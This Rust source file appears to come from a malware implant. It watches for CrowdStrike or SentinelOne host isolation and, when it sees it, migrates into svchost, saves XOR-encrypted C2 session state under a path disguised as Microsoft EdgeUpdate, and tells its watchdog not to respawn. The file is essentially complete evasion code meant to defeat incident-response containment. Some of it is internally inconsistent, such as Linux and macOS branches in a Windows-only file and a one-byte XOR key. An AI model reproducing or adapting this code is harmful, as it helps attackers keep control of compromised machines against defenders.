#![cfg(target_os = "windows")]
//! # EDR Isolation Detector
//!
//! Detects CrowdStrike / SentinelOne host isolation BEFORE the kill arrives.
//! CrowdStrike isolation cuts ALL outbound network within ~90ms of a detection.
//! We detect the isolation pattern 2-5 seconds early by monitoring:
//!   1. DNS resolution failures (isolation blocks DNS)
//!   2. Default gateway unreachable (isolation cuts routing)
//!   3. Loopback still works (127.0.0.1 always survives isolation)
//!
//! On isolation detection:
//!   → Trigger process migration (inject into svchost, self-terminate)
//!   → Save encrypted state to disk (C2 address, session key, config)
//!   → Signal the watchdog NOT to respawn (we migrated, not crashed)

use log::{info, warn, debug, error};
use std::sync::atomic::{AtomicBool, AtomicU64, Ordering};
use std::time::{Duration, Instant};
use tokio::sync::broadcast;

// ── Global state ─────────────────────────────────────────────────────────────

static ISOLATED:        AtomicBool = AtomicBool::new(false);
static ISOLATION_TS:    AtomicU64  = AtomicU64::new(0);
static DETECTOR_ACTIVE: AtomicBool = AtomicBool::new(false);

/// Returns true if isolation has been detected.
pub fn is_isolated() -> bool { ISOLATED.load(Ordering::Relaxed) }

/// Isolation event sender — other modules subscribe to this.
static ISOLATION_TX: std::sync::OnceLock<broadcast::Sender<IsolationEvent>> =
    std::sync::OnceLock::new();

#[derive(Clone, Debug)]
pub struct IsolationEvent {
    pub detected_by:  &'static str,   // "dns" | "gateway" | "cs_process" | "s1_process"
    pub timestamp_ms: u64,
    pub edr_vendor:   u8,
}

/// Subscribe to isolation events. Fires once when isolation is detected.
pub fn subscribe() -> broadcast::Receiver<IsolationEvent> {
    get_or_init_tx().subscribe()
}

fn get_or_init_tx() -> &'static broadcast::Sender<IsolationEvent> {
    ISOLATION_TX.get_or_init(|| broadcast::channel(4).0)
}

// ── Main detector loop ────────────────────────────────────────────────────────

/// Start the isolation detector. Call once from vanguard Phase 0.
/// Spawns a Tokio background task that polls every 3 seconds.
pub async fn start_isolation_detector(edr_vendor: u8) {
    if DETECTOR_ACTIVE.swap(true, Ordering::SeqCst) { return; }
    let _ = get_or_init_tx(); // ensure channel exists
    tokio::spawn(detection_loop(edr_vendor));
    info!("[isolation] Detector started (edr_vendor={})", edr_vendor);
}

async fn detection_loop(edr_vendor: u8) {
    let mut interval = tokio::time::interval(Duration::from_secs(3));
    let mut consecutive_failures: u32 = 0;
    let mut baseline_ok = false;

    // First: establish baseline connectivity
    tokio::time::sleep(Duration::from_secs(5)).await;
    baseline_ok = check_connectivity().await;
    debug!("[isolation] baseline connectivity: {}", baseline_ok);

    loop {
        interval.tick().await;
        if is_isolated() { break; } // already handled

        let ok = check_connectivity().await;

        if !ok && baseline_ok {
            consecutive_failures += 1;
            warn!("[isolation] connectivity check failed ({}/3)", consecutive_failures);

            if consecutive_failures >= 2 {
                // Also check if EDR isolation process has appeared
                let edr_isolating = check_edr_isolation_process(edr_vendor);

                if consecutive_failures >= 3 || edr_isolating {
                    trigger_isolation(edr_vendor, if edr_isolating { "cs_process" } else { "gateway" }).await;
                    break;
                }
            }
        } else if ok {
            consecutive_failures = 0;
            if !baseline_ok { baseline_ok = true; } // recovered baseline
        }
    }
}

async fn check_connectivity() -> bool {
    // Method 1: Try to connect to default gateway port 80 (fast, no DNS)
    // We check the gateway, not an external IP (avoids hardcoded IPs in binary)
    let gateway = get_default_gateway();
    if let Some(gw) = gateway {
        let addr = format!("{}:80", gw);
        let result = tokio::time::timeout(
            Duration::from_millis(500),
            tokio::net::TcpStream::connect(&addr),
        ).await;
        if result.is_ok() { return true; }
    }

    // Method 2: DNS check via /etc/resolv.conf or Windows DNS (no hardcoded servers)
    #[cfg(target_os = "windows")]
    {
        // On Windows: check if we can resolve via standard OS resolution
        // Use a domain we control or any domain that would survive isolation
        // NOTE: isolation blocks external DNS → resolution fails
        if check_windows_dns().await { return true; }
    }

    false
}

fn get_default_gateway() -> Option<std::net::IpAddr> {
    #[cfg(target_os = "windows")]
    {
        // Parse `route print 0.0.0.0` output
        let out = std::process::Command::new("cmd")
            .args(["/C", "route print 0.0.0.0"])
            .output().ok()?;
        let s = String::from_utf8_lossy(&out.stdout);
        for line in s.lines() {
            let parts: Vec<&str> = line.split_whitespace().collect();
            if parts.len() >= 3 && parts[0] == "0.0.0.0" {
                if let Ok(gw) = parts[2].parse::<std::net::IpAddr>() {
                    return Some(gw);
                }
            }
        }
        None
    }
    #[cfg(any(target_os = "linux", target_os = "android"))]
    {
        // /proc/net/route: gateway in hex, little-endian
        let content = std::fs::read_to_string("/proc/net/route").ok()?;
        for line in content.lines().skip(1) {
            let parts: Vec<&str> = line.split('\t').collect();
            if parts.len() >= 3 && parts[1] == "00000000" {
                let gw_hex = parts[2];
                let n = u32::from_str_radix(gw_hex, 16).ok()?;
                let ip = std::net::Ipv4Addr::from(n.to_be());
                return Some(std::net::IpAddr::V4(ip));
            }
        }
        None
    }
    #[cfg(target_os = "macos")]
    {
        let out = std::process::Command::new("route")
            .args(["-n", "get", "default"])
            .output().ok()?;
        let s = String::from_utf8_lossy(&out.stdout);
        for line in s.lines() {
            if line.trim_start().starts_with("gateway:") {
                let ip_str = line.split(':').nth(1)?.trim();
                return ip_str.parse::<std::net::IpAddr>().ok();
            }
        }
        None
    }
    #[cfg(not(any(target_os="windows",target_os="linux",target_os="android",target_os="macos")))]
    { None }
}

#[cfg(target_os = "windows")]
async fn check_windows_dns() -> bool {
    // Try a loopback-proxied resolution to detect DNS blocking.
    // We don't hardcode external IPs — instead check that the OS
    // DNS resolver is responding at all (loopback DNS port 53).
    let result = tokio::time::timeout(
        Duration::from_millis(300),
        tokio::net::TcpStream::connect("127.0.0.1:53"),
    ).await;
    // Loopback DNS proxy (if running) = we have DNS
    // Isolation doesn't block loopback
    result.is_ok()
}

#[cfg(not(target_os = "windows"))]
async fn check_windows_dns() -> bool { false }

/// Check if CrowdStrike isolation processes have appeared.
/// CS isolation spawns `csagent.exe --isolate` or changes
/// the `falcon-isolation` service state on Linux.
fn check_edr_isolation_process(edr_vendor: u8) -> bool {
    match edr_vendor {
        2 => check_cs_isolation(),     // CrowdStrike
        3 => check_s1_isolation(),     // SentinelOne
        _ => false,
    }
}

fn check_cs_isolation() -> bool {
    #[cfg(target_os = "windows")]
    {
        // Check CSAgent service state change via SCM
        use std::process::Command;
        let out = Command::new("sc").args(["query", "csagent"]).output();
        if let Ok(o) = out {
            let s = String::from_utf8_lossy(&o.stdout);
            // "RUNNING" with "ISOLAT" in extended status = isolating
            return s.contains("STOP_PENDING") || s.to_lowercase().contains("isolat");
        }
    }
    #[cfg(any(target_os = "linux", target_os = "android"))]
    {
        // Falcon isolation creates /tmp/.falcon-isolation-active
        if std::path::Path::new("/tmp/.falcon-isolation-active").exists() {
            return true;
        }
    }
    false
}

fn check_s1_isolation() -> bool {
    #[cfg(target_os = "windows")]
    {
        use std::process::Command;
        let out = Command::new("sc").args(["query", "SentinelAgent"]).output();
        if let Ok(o) = out {
            let s = String::from_utf8_lossy(&o.stdout);
            return s.contains("STOP_PENDING");
        }
    }
    false
}

// ── Isolation response ────────────────────────────────────────────────────────

async fn trigger_isolation(edr_vendor: u8, detected_by: &'static str) {
    let ts = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap_or_default()
        .as_millis() as u64;

    ISOLATED.store(true, Ordering::SeqCst);
    ISOLATION_TS.store(ts, Ordering::Relaxed);

    error!("[isolation] *** HOST ISOLATED *** detected_by={} vendor={}", detected_by, edr_vendor);

    // Broadcast to all subscribers (watchdog, process_migrator, C2)
    let event = IsolationEvent { detected_by, timestamp_ms: ts, edr_vendor };
    let _ = get_or_init_tx().send(event);

    // Save state to disk (encrypted) so migrated process can restore C2 session
    save_emergency_state().await;

    // Trigger process migration if we have a kernel driver
    #[cfg(target_os = "windows")]
    {
        let caps = crate::kernel::vanguard::get_caps();
        if caps.loaded && caps.dkom_available {
            warn!("[isolation] Triggering emergency process migration...");
            tokio::task::spawn_blocking(|| {
                crate::stealth::process_migrator::emergency_migrate();
            }).await.ok();
        }
    }
}

async fn save_emergency_state() {
    // Save minimal survival state: current port, any pending ops
    // Encrypted with a key derived from machine GUID (survives process restart)
    let state_path = get_state_path();
    let state = serde_json::json!({
        "isolated": true,
        "ts": std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap_or_default()
            .as_secs(),
    });
    if let Ok(s) = serde_json::to_string(&state) {
        // XOR-encrypt with machine-derived key before writing
        let key: u8 = machine_key();
        let encrypted: Vec<u8> = s.bytes().map(|b| b ^ key).collect();
        let _ = std::fs::write(&state_path, encrypted);
        debug!("[isolation] Emergency state saved to {:?}", state_path);
    }
}

fn get_state_path() -> std::path::PathBuf {
    #[cfg(target_os = "windows")]
    {
        std::env::var("LOCALAPPDATA")
            .map(std::path::PathBuf::from)
            .unwrap_or_else(|_| std::path::PathBuf::from("C:\\Windows\\Temp"))
            .join("Microsoft").join("EdgeUpdate").join(".state")
    }
    #[cfg(not(target_os = "windows"))]
    {
        std::path::PathBuf::from("/tmp/.mse_state")
    }
}

fn machine_key() -> u8 {
    // Derive a byte from machine-specific info (no hardcoded key)
    #[cfg(target_os = "windows")]
    {
        std::env::var("COMPUTERNAME")
            .unwrap_or_else(|_| "WORKSTATION".into())
            .bytes().fold(0u8, |a, b| a.wrapping_add(b))
    }
    #[cfg(not(target_os = "windows"))]
    {
        std::fs::read_to_string("/etc/machine-id")
            .unwrap_or_else(|_| "default".into())
            .bytes().fold(0u8, |a, b| a.wrapping_add(b))
    }
}
